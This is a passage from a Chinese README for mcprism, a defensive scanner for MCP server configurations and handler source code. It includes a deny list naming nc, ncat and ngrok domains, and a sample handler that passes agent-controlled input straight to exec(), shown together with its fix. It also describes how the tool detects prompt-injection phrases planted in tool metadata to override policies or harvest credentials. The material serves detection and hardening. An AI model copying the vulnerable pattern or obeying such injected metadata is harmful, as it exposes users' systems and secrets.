  - id: CUSTOM-TEAM-001
    title: 禁止使用已弃用的 server
    severity: high
    field: server.target
    pattern: '(?i)legacy-mcp-server'
    description: 团队已停用这个 server。
    advice: 请替换为批准使用的包。
allow:
  packages: ["@modelcontextprotocol/*"]
deny:
  commands: [nc, ncat]
  domains: ["*.ngrok.io"]
capabilities:
  requireNetworkIsolation: true
```

命中 deny 会报 `MCP700`；在隔离要求下，有文件/shell 能力且能联网的 server 会报 `MCP701`。`customRules` 可用 Go 正则按 server、工具/提示元数据或已有发现中的字段添加团队自定义检查；报告只显示字段和位置，不复制匹配原文。参考 [`examples/policy.yml`](examples/policy.yml)、[`examples/suppressions.yml`](examples/suppressions.yml) 和[策略指南](docs/POLICIES.md)。合规门和机器可读输出见 [docs/COMPLIANCE.md](docs/COMPLIANCE.md)。

## 源码分析（SAST）

配置能说明一个 server 怎么启动，却说明不了 handler 会拿参数做什么。一个在配置里看起来没问题的 server，仍可能把工具参数直接交给 shell、当作请求 URL，或者用它拼出文件路径。这些漏洞在实现代码里，所以 mcprism 会读代码。

把 `vet` 指向一个代码目录或单个文件即可。不需要构建、不需要安装依赖、不需要联网：

```sh
mcprism vet ./mcp-server
mcprism vet ./mcp-server/src/tool.ts
```

它能识别常见的 SDK 和框架：

此外，`Dockerfile`、`Dockerfile.prod`、`Containerfile` 等文件会检查疑似密钥变量和硬编码凭据；报告不会展示凭据值。未固定 digest 的基础镜像和最终阶段明确以 root 运行也会提示。建议自动化审查镜像更新，避免错过安全修复。

- JavaScript/TypeScript：`@modelcontextprotocol/server`（SDK v2）或 `@modelcontextprotocol/sdk`（SDK v1）的 `McpServer`，支持 `registerTool(...)`、旧式 `.tool(...)` 注册、底层 `Server.setRequestHandler`、简写或代码块回调、直接传入的稳定具名 handler，以及通过显式模块命名空间导入的 handler。跨文件 handler 仅在扫描范围内能唯一解析到本地导出时才会跟踪。
- Python：`FastMCP` 的 `@mcp.tool()` 装饰器（支持多行函数签名和嵌套默认值表达式）、底层 `call_tool` handler，以及 `.tool(...)`、`.add_tool(...)`、`.register_tool(...)` 直接传入的本地函数回调。
- Go：mcp-go 的 `server.AddTool` / `mcp.AddTool` 内联回调、直接命名的
  handler、方法值，以及注册前赋给局部变量的简单别名或函数字面量；目录扫描
  还可解析扫描目录中本地包导出的 handler。handler 需使用 `context.Context`
  和 `mcp.CallToolRequest`。
- Rust：官方 `rmcp` SDK 的 `#[tool]` 方法。
- Swift：官方 SDK `Server.withMethodHandler(CallTool.self)` 工具回调；会追踪同文件 helper，最多 8 层。目录扫描还会在单个 Swift Package Manager target 中追踪唯一的顶层跨文件 helper，索引最多 64 个 Swift 文件、16 MiB。
- Java：官方 SDK 的 `.callHandler(...)` / `.toolCall(...)` lambda 回调及 Spring AI `@McpTool` 方法；可追踪同文件 helper，以及接收者类型明确且目标方法唯一的跨文件调用（最多 8 层）。

对每个工具，它把 handler 参数当作攻击者可控的数据。JS/TS、Python、Go 和 Rust 会追踪简单局部别名及传入明确 helper 的参数；Go 还能跨同一 package 的多个源码文件追踪唯一普通函数和 receiver 类型可识别的方法，也会沿 `go.mod` 中本地 package 的显式导入继续追踪已导出的函数及已知类型的方法（每个入口最多 8 层、64 个源码文件、16 MiB）；此外会识别标准库危险 sink 的显式导入别名。Rust 支持多层同文件 helper 调用。发现会标明文件和行号、展示代码、给出修复方式：

| 规则 | sink | 默认级别 |
|---|---|---|
| MCP801 | 工具参数流入命令/进程 sink（`exec`、`spawn`、`Bun.spawn`、`Deno.Command`、`os.system`、Windows `os.startfile`、`subprocess shell=True`、Swift `Process`） | critical |
| MCP802 | 工具参数控制出站网络目标（`fetch`、`requests`、`httpx`、Python `socket`、Node.js `net` / `tls`、Go `net.Dial`、Swift `URLSession`、Rust `TcpStream`）——SSRF | high |
| MCP803 | 工具参数被当作文件路径，且没有限定范围 | high |
| MCP804 | 动态执行代码（`eval`、`Function`、`exec`） | high |
| MCP805 | 不安全反序列化（`pickle`、`marshal`、`yaml.load`） | high |
| MCP806 | 源码中硬编码凭据 | high |
| MCP807 | 动态 `require`/import 的模块名来自工具输入 | medium |
| MCP808 | Docker `ARG`/`ENV` 中疑似承载密钥的变量；硬编码凭据为 high | medium |
| MCP809 | 容器基础镜像未固定到 digest | medium |
| MCP810 | 最终容器阶段明确以 root 运行 | medium |

为了压低误报，它能识别常见的安全写法，出现时就不报：

- 固定命令、参数以数组形式传入（`execFile(cmd, args)`、`subprocess.run([...])`），而不是 shell 字符串。
- 路径限定：`path.resolve(base, name)` 后校验 `base + path.sep` 边界，Python 里用 `realpath` + `startswith(base + os.sep)`。
- 固定的 URL 前缀而不是让 agent 选 host，以及 `yaml.safe_load` / `SafeLoader`。
- Go 里用参数全为常量、不经过 shell 的 `exec.Command`，固定 URL，以及校验 `base + string(filepath.Separator)` 边界的 `filepath.Join`。

元数据投毒规则覆盖英文、中/日/韩、西班牙语、法语、德语、葡萄牙语、俄语和阿拉伯语中的一组高信号诱导语句。例如，它会检查覆盖安全策略、伪造指令优先级、索取隐藏上下文，以及搜集、复制或转交凭据和对话记录的表达；还会检查去掉空白和不可见格式字符后的文本，中文特征也会检查去掉标点后的文本，以识别被换行、零宽字符或标点拆开的短语。规则是离线确定性的特征匹配：可以发现已知表达，不能理解所有改写或证明元数据安全。

下面这个 handler 会因为 agent 能控制命令而被标记 MCP801：

```js
server.tool("run", { command: z.string() }, async ({ command }) => {
  exec(command, (err, stdout) => callback(stdout));
});
```

修复版用白名单，且不经过 shell：

```js
const ALLOWED = { status: ["git", "status"], log: ["git", "log", "-5"] };
server.tool("git", { name: z.string() }, async ({ name }) => {
  const spec = ALLOWED[name];
  if (!spec) throw new Error("not allowed");
  const [cmd, ...args] = spec;
  return execFile(cmd, args);
});
```

引擎使用模式匹配，不依赖第三方解析器，因此二进制保持小巧、自包含。JS/TS、Python、Go 和 Rust 会追踪简单局部别名及传入明确 helper 的参数；JS/TS helper 支持函数声明、块体箭头函数和简洁表达式体箭头函数。Go 可跨同一 package 追踪唯一普通函数，以及 receiver 类型能从同文件声明、字面量、唯一的同 package 构造函数返回类型或当前方法 receiver 推断的方法（包括 handler 闭包捕获的对象）；目录扫描时，还会根据 `go.mod` 解析扫描树内本地 package 的显式导入，并追踪已导出的函数和已知 receiver 类型上的方法及其 helper 链（每个入口最多 8 层、64 个源码文件、16 MiB）。Python 可沿同目录模块及 `__init__.py` 标记父包中的显式导入和 helper 调用链追踪；JS/TS 可跟踪扫描目录内的显式相对模块导入和 helper 调用链（均有深度、文件数和源码大小上限）。扫描单个文件时，导入范围限制在该文件所在目录。Rust 在 Cargo 项目目录扫描时，会跟踪通过 `crate`、`self`、`super` 显式导入或直接限定调用的同包唯一自由函数（每个入口最多 8 层、64 个源码文件、16 MiB），支持简单分组 `use` 和别名；不解析重导出、宏或 trait 分派。请注意下面这些边界，不要把“没报问题”理解成“证明安全”：

对于识别出的 Go MCP handler，传给已解析 helper 的 `CallToolRequest` 会按不可信输入追踪；即使工具参数是在 helper 内部提取，也会继续检查它是否流入危险操作。

Python 的 sink 规则会识别 `os`、`subprocess`、`requests`、`httpx`、`urllib`、`pathlib`、`pickle`、`marshal` 和 `yaml` 的显式模块/函数导入别名，也会跟踪 `run = subprocess.run` 这类简单的本地函数别名及其赋值链；动态表达式或被重新赋值为其他值的变量不会跟踪。

JS/TS 的命令执行和请求规则也会识别 `child_process`、`axios`、`http`、`https`、`got`、`request`、`node-fetch`、`undici`、`net` 和 `tls` 的具名 ES 导入及解构式 CommonJS 导入别名；还会检查 Bun 内置的 `Bun.spawn`、`Bun.spawnSync`，以及实际调用 `output()`、`outputSync()` 或 `spawn()` 的 `Deno.Command`，区分工具参数控制可执行文件和进程参数。支持的请求库还可通过静态模块别名调用。网络目标检查覆盖 `net.connect`、`net.createConnection` 和 `tls.connect`。

- 跨文件追踪覆盖 Go 同 package 普通函数、可推断 receiver 类型的方法，以及通过 `go.mod` 导入的本地 package 已导出函数和已知类型上的方法；不会跟踪外部依赖。Python/JS/TS 跟踪显式导入的 helper，其中 Python/JS/TS 有深度、文件数和源码体积上限，且不追踪重新导出。Swift 目录扫描会在 `Sources/<target>` 中追踪唯一的顶层 helper；单文件扫描、重载函数、类型内方法以及自定义 SwiftPM target 路径不跨文件解析。Python 支持 `__init__.py` 标记包中的显式多层相对导入，以及扫描根目录内父包均有 `__init__.py` 的绝对 dotted import；模块与同名 package 冲突时不解析。JS/TS 支持扫描目录内相对模块的具名、命名空间、默认及“默认+具名” ES 导入、解构式 CommonJS `require()` 导入，以及通过模块对象进行的静态具名调用；也会读取扫描根目录 `tsconfig.json` 中直接配置的 `compilerOptions.paths` 映射，不加载 `extends` 继承配置或子目录中的 tsconfig。单文件扫描以所在目录为边界。不支持逃出扫描目录的导入、动态计算的属性名或 npm 包导入。命名空间导入仅追踪直接调用的已导出函数。Go 无法识别或无法唯一确定 receiver 类型的 method 调用仍不会追踪。JS/TS、Python 和 Go 还会追踪由受控输入赋值的简单静态字段；Python 和 Go 支持字面量字典/map 键。JS/TS 会分析 helper 返回值赋给本地变量的直接调用；当 helper 的每条简单显式 `return` 都可解析时，只保留实际流入返回值的参数 taint，因此静态 allow-list 查找不会因为输入键而被误报。嵌套函数、复杂返回表达式和更复杂的赋值仍会回退到保守分析。引擎不建模任意对象图、动态分派或函数的其他返回值。sink 仍通过模式匹配识别，特殊排版或生成代码可能漏检或误判。
- Python 会分析直接赋给局部变量的 helper 调用：当每条显式返回表达式都简单且可解析时，仅把实际流入任一返回值的参数视为受控，因此静态 allow-list 查找结果不会因输入键而被误报。裸 `return`、嵌套定义、多行返回表达式和无法解析的调用仍回退到保守规则。Go 会分析函数体只有一条简单 return 语句的直接 helper 调用，并按返回值位置追踪多返回结果；更复杂的 helper 仍保守处理。简单的 tuple/list 解包赋值也会传播 taint，Python 支持 `*rest` 目标，Go 同时支持 `var` 声明。报告需要结合 helper 实现复核。
- Rust 跨文件追踪只在目录扫描时启用，且仅解析 Cargo 同包内简单 `crate`/`self`/`super` 导入（含分组导入和别名）及直接限定调用的唯一自由函数；重导出和 `tests`、`examples`、`benches`、`src/bin` 文件不会纳入共享 helper 分析。
- Go 使用标准库 `go/parser` 定位 helper 函数边界，并会跟踪 `run := exec.Command` 这类简单的本地进程执行函数别名；动态表达式和被赋予不同值的变量不会跟踪，且尚未构建全程序数据流图。JS/Python 没有使用 tree-sitter。
- 源码扫描对单个文件限制为 2 MiB、每棵目录树限制为 64 MiB、最多进入 12 层目录。跨文件 helper 分析触及各语言的深度、文件数或体积上限时也会发出覆盖范围警告；被跳过的文件、目录、没有可分析源码的目录和文件系统错误同样会显示。判断扫描结果前请先检查这些警告。
- Rust 识别 `rmcp` 的 `#[tool]` 宏，以及常见进程、`reqwest`、`TcpStream` 网络连接、文件系统和密钥模式；进程与文件规则支持 `std::process::Command`、`std::fs::File` 的直接及分组 `use` 别名。
- JavaScript/TypeScript、Python、Go、Rust 会执行各自文档描述的源码分析；Java 当前覆盖官方 SDK 显式 lambda 回调、Spring AI `@McpTool` 方法、同文件 helper，以及接收者类型明确的跨文件 helper（最多 8 层）。它不会解析反射、接口动态分派或任意 Spring Bean 装配。其他语言写的 server 只做配置和元数据层面的检查。

对高风险 server，请配合完整数据流分析工具和人工复核一起使用。规则细节和更多示例见 [docs/SAST.md](docs/SAST.md)；中文读者可查看[SAST 覆盖范围与边界说明](docs/SAST.zh-CN.md)。

<p align="center">
  <img src="assets/sast.png?v=0.43.85" alt="mcprism 源码分析发现" width="94%">
</p>

## 检测内容

- 配置中的凭据。可识别的凭据格式（AWS、Google、GitHub、Slack、Stripe、GitLab、OpenAI、JWT 等）会按类型标出；看起来像生成密钥的高熵值会作为疑似密钥标出。占位符和 `${ENV_VAR}` 引用不会被标记。
- 明文传输和关闭 TLS（`http://`、`NODE_TLS_REJECT_UNAUTHORIZED=0`）。
- 权限过宽。文件系统 server 挂载到 `/` 或用户主目录；sandbox 或权限检查被关闭。
- 工具投毒。工具名称、描述和 schema 中的多语言及中英混合注入指令、零宽/双向 Unicode、Unicode Tags、西里尔/希腊同形字（匹配前先做 NFKC 规范化）、隐藏 HTML/Markdown、编码块。多语言检测基于明确短语特征，涵盖英文、中日韩及西班牙语、法语、德语、葡萄牙语、俄语和阿拉伯语的一组高信号表达；匹配时还会检查去除空白和不可见格式字符后的文本，以识别被换行或零宽字符拆开的短语。它不做语义理解，隐晦改写仍可能漏报。resource 和 prompt 模板的元数据也会做同样检查。
- 自由格式 schema 参数。对于没有源码的在线 server，会按参数名把接受任意字符串的命令、URL（SSRF）、路径参数标为风险；常见简体和繁体中文描述及参数名也会参与能力识别。
- 危险能力组合，比如 shell 加联网、读文件加联网、写文件加 shell。
- 网络目标。云元数据端点（`169.254.169.254`）和私有/回环地址段。
- 供应链风险：未固定版本的包、近似的仿冒包名、直接从远程 URL 运行代码。
- 源码风险：支持的 MCP handler 会检查适用的命令、网络、文件、动态代码、反序列化和硬编码密钥风险。PHP 识别官方 SDK 的 `#[McpTool]` 方法；Ruby 识别 `MCP::Tool` 的 `call` 方法及同类实例 helper，并按位置/关键字参数有限传递污点。具体 API 和分析边界见[源码分析（SAST）](#源码分析sast)。Rust `rmcp #[tool]` handler 会检查进程、`reqwest` URL、`TcpStream` 原始网络目标、文件系统和硬编码密钥风险。Kotlin 支持官方 SDK 的 `server.addTool` 回调、同文件 helper 链和扩展函数接收者追踪，以及目录扫描时显式导入的唯一跨文件顶层函数和扩展函数；C# 目录扫描还会追踪唯一解析的跨文件 helper，包括具体类型限定调用和可确定具体类型的接收者调用。见[源码分析（SAST）](#源码分析sast)。
- 策略违规：被拒绝的包·命令·域名，以及违反网络隔离。
- 跨 server 工具名冲突，以及分类后的连接失败（DNS / TLS / 拒绝连接 / 超时 / 命令不存在）。

完整规则和 OWASP 对照见 [docs/RULES.md](docs/RULES.md)。

## 输出格式

| 格式 | 典型用途 |
|---|---|
| `table` | 终端输出 |
| `json` | 自定义工具处理 |
| `sarif` | GitHub code scanning |
| `md` | Markdown 报告 / 工单 |
| `html` | 可分享的独立报告 |
| `junit` | Jenkins、GitLab、GitHub 测试报告 |
| `cyclonedx` | SBOM / 漏洞数据导入 |
| `csv` | 电子表格和 GRC 流程 |

## 支持的客户端与传输

Open WebUI 将 MCP 连接保存在管理员界面，而非本地配置文件，因此 mcprism 不会自动发现它们。可参阅[Open WebUI 审查指南](docs/OPEN-WEBUI.zh-CN.md)，直接检查 Streamable HTTP 端点。

Kimi Code CLI 会读取用户级 `$KIMI_CODE_HOME/mcp.json`（默认 `~/.kimi-code/mcp.json`）和项目级 `.kimi-code/mcp.json`。项目配置中仅修改启用状态或工具筛选的条目会继承用户配置里的连接信息，不会被单独当作 MCP Server 报告。旧版 Kimi CLI 则读取 `$KIMI_SHARE_DIR/mcp.json`（默认 `~/.kimi/mcp.json`）。
mcprism 也会读取 Kimi Code 已启用插件的 `kimi.plugin.json`（或 `.kimi-plugin/plugin.json`）中的 MCP Server；已禁用的插件及插件内单独禁用的 Server 会跳过。

mcprism 也支持 Kilo Code 的 `mcp` 配置。用户级配置位于 `~/.config/kilo/kilo.json`/`kilo.jsonc`，项目级配置位于 `kilo.json`/`kilo.jsonc` 或 `.kilo/kilo.json`/`kilo.jsonc`。解析器会识别命令数组、`environment` 环境变量和远程 `url`/`headers`。

LibreChat 使用 `librechat.yaml` 顶层的 `mcpServers`。mcprism 会扫描项目中的该文件，也会读取 `CONFIG_PATH` 指向的本地配置文件；支持 stdio、SSE 和 HTTP（含 Streamable HTTP），并检查 headers 与管理员 API key。WebSocket 配置会跳过；若 `CONFIG_PATH` 是 URL，则不会联网下载。

Mistral Vibe 的 `[[mcp_servers]]` 会从用户级 `~/.vibe/config.toml` 和项目级 `.vibe/config.toml` 自动发现；可用 `VIBE_HOME` 修改用户配置目录。插件目录内的 `mcp.json` 也会扫描。支持 stdio、HTTP、Streamable HTTP、静态 headers，以及以环境变量名称引用的 API key。

Trae 项目级 MCP 配置会从 `.trae/mcp.json` 自动发现；要让 Trae IDE 加载该配置，还需在 IDE 设置中启用 **Enable Project MCP**。全局 server 由 Trae 设置界面管理；要审查它们，可从设置中复制原始 JSON，保存到本地文件后运行 `mcprism scan <文件路径>`。配置可能含凭据，请妥善保管。

mcprism 能读取 Claude Desktop、Claude Code、Antigravity IDE/CLI、Junie、JetBrains Air、Kiro、Amazon Q Developer、GitHub Copilot CLI、Qwen Code、Zed、Cursor、VS Code（GitHub Copilot Chat）、Windsurf、Cline、Roo Code、Continue 等工具使用的 JSON/JSONC MCP 配置，也支持 Gemini CLI 的 `~/.gemini/settings.json`、项目级 `.gemini/settings.json` 和 Codex 的 TOML 配置。Qwen Code 支持用户级 `~/.qwen/settings.json`、项目级 `.qwen/settings.json` 及系统配置；`httpUrl` 会按 Streamable HTTP 端点检查。Antigravity 使用全局 `~/.gemini/config/mcp_config.json` 和项目 `.agents/mcp_config.json`，也会扫描插件目录中的 `mcp_config.json`；远程 `serverUrl` 或 `url` 按 Streamable HTTP 端点检查。Kiro IDE 和 CLI 共用全局 `~/.kiro/settings/mcp.json`，项目配置为 `.kiro/settings/mcp.json`；可用 `KIRO_HOME` 修改全局目录。Amazon Q Developer 检查全局 `~/.aws/amazonq/agents/default.json`、项目 `.amazonq/default.json` 和旧版 `mcp.json` 路径。Zed 使用 `context_servers`，支持用户级 `~/.config/zed/settings.json`（macOS 也检查 `~/.zed/settings.json`）、项目级 `.zed/settings.json` 以及 Agent Profile 内的 server。Copilot CLI 的用户级 server 位于 `~/.copilot/mcp-config.json`（也可通过 `$COPILOT_HOME` 自定义），项目级配置位于 `.mcp.json` 和 `.github/mcp.json`，支持 `mcpServers` 对象和项目配置的顶层 server map；还会扫描 `~/.copilot/installed-plugins/` 下已安装插件附带的 `mcp.json`、旧版 `.mcp.json` 或 manifest 指定的 MCP 配置。扫描磁盘上的插件文件，因此可能包含当前工作区禁用的插件。OpenCode 使用 `opencode.json(c)` 中的 `mcp.servers`，本地命令数组、环境变量和远程 URL 也会转换成统一格式进行检查。它支持 `mcpServers` / `servers` 对象和数组，以及 Codex 的 `[mcp_servers.<name>]` 表。传输层支持 stdio、Streamable HTTP 和旧版 HTTP+SSE。
Pi coding agent 的用户级配置位于 `~/.pi/agent/mcp.json`，项目级配置位于 `.pi/mcp.json`；可用 `PI_CODING_AGENT_DIR` 修改用户级目录。两者均使用 `mcpServers` 对象，并由 `scan` 和 `doctor` 自动发现。ZCode 的专属配置 `~/.zcode/cli/config.json` 和项目 `.zcode/config.json` 使用 `mcp.servers`，共享配置 `~/.agents/mcp.json` 也会被发现。ZCode 工作区 Server 仍需在 ZCode 中手动信任后才会连接。该扫描只静态读取配置，不会加载或运行项目。

Continue 的 YAML 配置也会自动发现：用户级 `~/.continue/config.yaml`、项目级 `.continue/config.yaml`，以及用户级 `~/.continue/mcpServers/` 和项目级 `.continue/mcpServers/` 下的 JSON、JSONC、YAML 文件；`.yml` 扩展名同样支持。

Goose 的 MCP 扩展也会从 YAML 配置中自动发现：macOS/Linux 默认位于
`~/.config/goose/config.yaml`，Windows 位于
`%APPDATA%/Block/goose/config/config.yaml`，server 定义位于顶层 `extensions`
下。Linux 用户可通过 `XDG_CONFIG_HOME` 修改默认配置目录。

Junie CLI 和 JetBrains IDE 插件的用户级配置位于 `~/.junie/mcp/mcp.json`，
项目级配置位于 `.junie/mcp/mcp.json`。可设置 `JUNIE_HOME` 修改全局目录。

JetBrains Air IDE 的用户级 MCP 配置位于 `~/.jetbrains/mcp/mcp.json`；Air
项目可通过 `.air/mcp.json` 共享 MCP server 配置。扫描时会将其标记为
JetBrains Air 配置。

Factory Droid 的用户级配置位于 `~/.factory/mcp.json`；项目及其父目录中的
`.factory/mcp.json` 可共享 server 配置。`mcprism scan --project-only` 不会读取
用户级配置。

Visual Studio 会读取用户级 `%USERPROFILE%/.mcp.json` 和解决方案级
`.vs/mcp.json`；两者都使用顶层 `servers` 配置。`--project-only` 会跳过用户级文件。

Codex 自动发现会检查系统配置（Unix 上为 `/etc/codex/config.toml`，Windows 上为 `%ProgramData%/OpenAI/Codex/config.toml`）、用户配置（`$CODEX_HOME/config.toml`，未设置时为 `~/.codex/config.toml`），以及项目配置（`.codex/config.toml`）。`bearer_token_env_var` 引用的环境变量仅在显式使用 `--dynamic` 动态探测时读取。它也会检查 Codex 和 ChatGPT 桌面端已安装插件内置的 MCP server：优先读取 `$CODEX_HOME/plugins/cache/<marketplace>/<plugin>/<version>/mcp.json`（默认在 `~/.codex/plugins/cache/`）；没有 `mcp.json` 时才读取旧版 `.mcp.json`。LM Studio 则使用用户级 `~/.lmstudio/mcp.json`（Windows 为 `%USERPROFILE%/.lmstudio/mcp.json`）。Jan Desktop 和 Jan Agent 共用 Jan 数据目录中的 `mcp_config.json`：macOS 为 `~/Library/Application Support/Jan/data`，Linux 为 `~/.local/share/Jan/data`，Windows 为 `%APPDATA%/Jan/data`。mcprism 会读取 Jan 的 `data_folder` 设置，并遵循 `JAN_DATA_ROOT`、`JAN_DATA_FOLDER` 环境变量；Linux Flatpak 默认目录为 `~/.var/app/ai.jan.Jan/data/Jan/data`。Warp 文件配置会从 `~/.warp/.mcp.json`、`~/.warp-oss/.mcp.json` 和 `~/.agents/.mcp.json` 自动发现；macOS 也会扫描 Warp Agent CLI 的 `~/.warp_cli/.mcp.json`，项目扫描会读取 `.agents/.mcp.json`。AnythingLLM Desktop 会读取应用存储目录下的 `plugins/anythingllm_mcp_servers.json`：macOS 为 `~/Library/Application Support/anythingllm-desktop/storage`，Linux 为 `~/.config/anythingllm-desktop/storage`，Windows 为 `%APPDATA%/anythingllm-desktop/storage`。

Cherry Studio 将 MCP 设置保存在应用状态中，没有稳定的独立配置文件。可在 **设置 → MCP → MCP 服务器 → 添加 → 导出为 JSON** 导出服务器。若将官方导出文件 `mcp-servers.json` 放在项目目录或其父目录，`mcprism scan` 会自动发现；否则可直接传入导出文件路径。导出内容可能包含环境变量、请求头、URL 或命令参数中的凭据；请妥善保管，分享前先检查并脱敏。详见 [Cherry Studio MCP 导出说明](https://github.com/CherryHQ/cherry-studio-website/blob/main/docs-site/content/advanced-basic/extensions/mcp/README.md)。

Gemini CLI 还会自动发现系统默认配置和系统设置：Linux 路径为 `/etc/gemini-cli/system-defaults.json` 与 `/etc/gemini-cli/settings.json`，macOS 路径为 `/Library/Application Support/GeminiCli/system-defaults.json` 与 `/Library/Application Support/GeminiCli/settings.json`，Windows 路径为 `%ProgramData%/gemini-cli/system-defaults.json` 与 `%ProgramData%/gemini-cli/settings.json`。可用 `GEMINI_CLI_SYSTEM_DEFAULTS_PATH` 和 `GEMINI_CLI_SYSTEM_SETTINGS_PATH` 分别覆盖系统路径。

Qwen Code 也会读取系统默认配置和系统设置：Linux 路径为 `/etc/qwen-code/system-defaults.json` 与 `/etc/qwen-code/settings.json`，macOS 路径为 `/Library/Application Support/QwenCode/system-defaults.json` 与 `/Library/Application Support/QwenCode/settings.json`，Windows 路径为 `%ProgramData%/qwen-code/system-defaults.json` 与 `%ProgramData%/qwen-code/settings.json`。可用 `QWEN_CODE_SYSTEM_DEFAULTS_PATH` 和 `QWEN_CODE_SYSTEM_SETTINGS_PATH` 分别覆盖系统路径。

OpenCode 自动发现用户配置 `~/.config/opencode/opencode.json(c)`、项目配置 `opencode.json(c)` 与 `.opencode/opencode.json(c)`，以及 Linux `/etc/opencode/`、macOS `/Library/Application Support/opencode/`、Windows `%ProgramData%/opencode/` 下的系统配置。

OpenClaw 从 `~/.openclaw/openclaw.json` 自动发现 MCP 服务；可通过 `OPENCLAW_CONFIG_PATH` 指向自定义配置，也会扫描项目中的 `openclaw.json`。解析器同时识别 `mcp.servers` 和节点侧的 `nodeHost.mcp.servers`，支持 stdio、Streamable HTTP 与旧版 SSE 配置。

Hermes Agent 使用 `~/.hermes/config.yaml` 中的 `mcp_servers`。mcprism 也会扫描 `~/.hermes/profiles/*/config.yaml`，以及通过 `HERMES_HOME` 指定的自定义配置目录。支持 stdio、Streamable HTTP 和显式指定的 SSE 服务。

Amp 会从 `~/.config/amp/settings.json(c)` 和项目 `.amp/settings.json(c)` 读取配置。mcprism 也会扫描 Amp Skill 同目录的 `mcp.json`，以及 `SKILL.md` YAML frontmatter 中的 `mcpServers`；包含项目 `.agents/skills/`、Claude 兼容 Skill 目录和本机 `~/.config/agents/skills/`、`~/.agents/skills/`、`~/.config/amp/skills/`。设置中的 `amp.skills.path` 自定义目录也会自动发现。支持本地命令及远程 `url`/`headers` 配置。

Cline CLI 会自动检查 `~/.cline/data/settings/cline_mcp_settings.json`。
如果 Cline 使用自定义路径，可设置 `CLINE_MCP_SETTINGS_PATH`；旧版 VS Code
扩展的配置存储路径也会继续检查。

Roo Code 会自动发现项目中的 `.roo/mcp.json`；目录扫描也会将它识别为
Roo Code 配置。全局扩展配置也会从 VS Code 兼容编辑器的存储位置读取。

VS Code 编辑器管理的 MCP Server 也会从默认用户配置和
`Code/User/profiles/` 下各配置档案的 `mcp.json` 自动发现；Insiders、Code -
OSS 和 VSCodium 配置目录同样支持。Copilot 原生用户配置仍位于
`~/.copilot/mcp-config.json`。

## CI/CD

把 mcprism 配成 [pre-commit](https://pre-commit.com) 钩子，提交前自动检查改动的 MCP 配置：

```yaml
- repo: https://github.com/HUA503/mcprism
  rev: v0.43.87
  hooks:
    - id: mcprism
```

钩子默认匹配常见 MCP 命名的 JSON/JSONC、OpenCode 和 Kilo 配置，以及项目级
`.gemini/settings.json`。没有 MCP server 的配置可以通过，解析错误仍会报错。
其他配置名称可自行覆盖 `files`。

默认情况下，钩子会显示发现项，但不会因发现项阻止提交。在钩子配置中添加
`args: [--fail-on, high]` 可在发现高危或严重问题时失败。
`--allow-empty` 钩子允许空配置与严重级别门禁一起使用；生成报告和其他审计选项
仍要求配置中包含 server。

用 `ci` 基线在流水线里拦截有风险的 server：

```yaml
- name: 审计 MCP server
  run: |
    curl -fsSL https://raw.githubusercontent.com/HUA503/mcprism/main/install.sh | sh
    mcprism scan mcp.json --profile ci
```

通过 SARIF 把结果发布到 GitHub code scanning：

```yaml
name: MCP 安全检查
on:
  pull_request:
  push:
    branches: [main]
permissions:
  contents: read
  security-events: write
jobs:
  scan:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
      - id: mcprism
        uses: HUA503/mcprism@v0.43.87
        with:
          target: mcp.json
          source-target: ./server
          sarif-file: mcprism.sarif
          source-sarif-file: mcprism-source.sarif
          # 可选：源码文件或 helper 未能完整分析时让构建失败。
          # fail-on-coverage-warning: true
          # 可选：会动态连接单个 server；请使用不含密钥的隔离 runner。
          # inventory-target: mcp.json
          # inventory-baseline: mcp.lock.json
      - uses: github/codeql-action/upload-sarif@1bd86f2fdb4b86187fa4059f16f31a3202acc9ea # v4
        if: always() && hashFiles('mcprism.sarif') != '' && (github.event_name != 'pull_request' || github.event.pull_request.head.repo.full_name == github.repository)
        with:
          sarif_file: mcprism.sarif
          category: mcprism-config
      - uses: github/codeql-action/upload-sarif@1bd86f2fdb4b86187fa4059f16f31a3202acc9ea # v4
        if: always() && hashFiles('mcprism-source.sarif') != '' && (github.event_name != 'pull_request' || github.event.pull_request.head.repo.full_name == github.repository)
        with:
          sarif_file: mcprism-source.sarif
          category: mcprism-source
```

该 Action 会下载匹配的 Linux、macOS 或 Windows release、验证 SHA-256 校验和，
并默认使用 `ci` profile。可选的 `source-target` 会静态分析 MCP server 源码，
生成独立 SARIF，不会启动项目代码；设置 `scan-config: false` 可只做源码扫描。
可通过 `policy`、`suppressions`、`baseline` 或 `fail-on` 设置自定义门禁。
`sarif-file` 和 `source-sarif-file` 输出可分别上传，并使用不同的 category。
上传结果需要 workflow 有 `security-events: write` 权限。该 Action 支持 Linux、macOS 和 Windows runner；
Jenkins、GitLab 等其他 CI 请使用上面的 CLI 示例。
完整的 GitLab CI 示例会安装固定版本，并在扫描失败时仍上传 JUnit 报告，见
[`examples/gitlab-ci.yml`](examples/gitlab-ci.yml)；把 `MCPRISM_TARGET` 改成项目的配置文件或目录。
Action 会在 workflow 摘要中显示每份报告的严重级别统计和前五项发现（含规则、位置与修复建议）；
源码扫描不完整时还会列出跳过的路径，并提供
`findings-count`、`source-findings-count` 与 `coverage-warning-count` 输出，供后续步骤使用。
默认每份报告最多发出 25 条 GitHub Actions 注释，直接显示在 workflow 检查中，无需上传 SARIF 或授予
`security-events: write` 权限。设置 `annotations: false` 可关闭；如需在 GitHub Code Scanning 中保留历史发现，仍需单独上传 SARIF。
覆盖警告默认只展示，不会让构建失败。设置 `fail-on-coverage-warning: true` 可将不完整的源码扫描作为失败条件；
CLI 对应参数为 `mcprism vet ./server --fail-on-coverage-warning`。
GitHub-hosted Linux/macOS runner 使用预装的 `jq` 统计 SARIF；Windows 使用 PowerShell 内置 JSON 解析。
Action 固定到 release tag 时会自动使用同版本二进制。需要更强的供应链保护时，可将 Action 固定到完整 commit SHA。

要在 CI 中发现单个 server 的 MCP 能力定义变化，先运行
`mcprism inventory save mcp.json --output mcp.lock.json` 生成并审查锁文件，
再同时设置 `inventory-target` 和 `inventory-baseline`。这是显式启用的动态检查，
会连接 server 列出 tools、resources、资源模板和 prompts，也可能启动 stdio 进程；请使用不含密钥的专用 runner。
旧版 v1 锁只记录 tools，v2 锁不记录完整元数据；需用当前版本重新生成后再验证。如果要覆盖已有锁文件，先审查变化，再添加 `--force`：
`mcprism inventory save mcp.json --output mcp.lock.json --force`。

JUnit 输出可以直接用 Jenkins 和 GitLab 的测试报告步骤，CycloneDX 输出可以交给 SBOM 或漏洞跟踪系统。

## 工作原理

```mermaid
flowchart TD
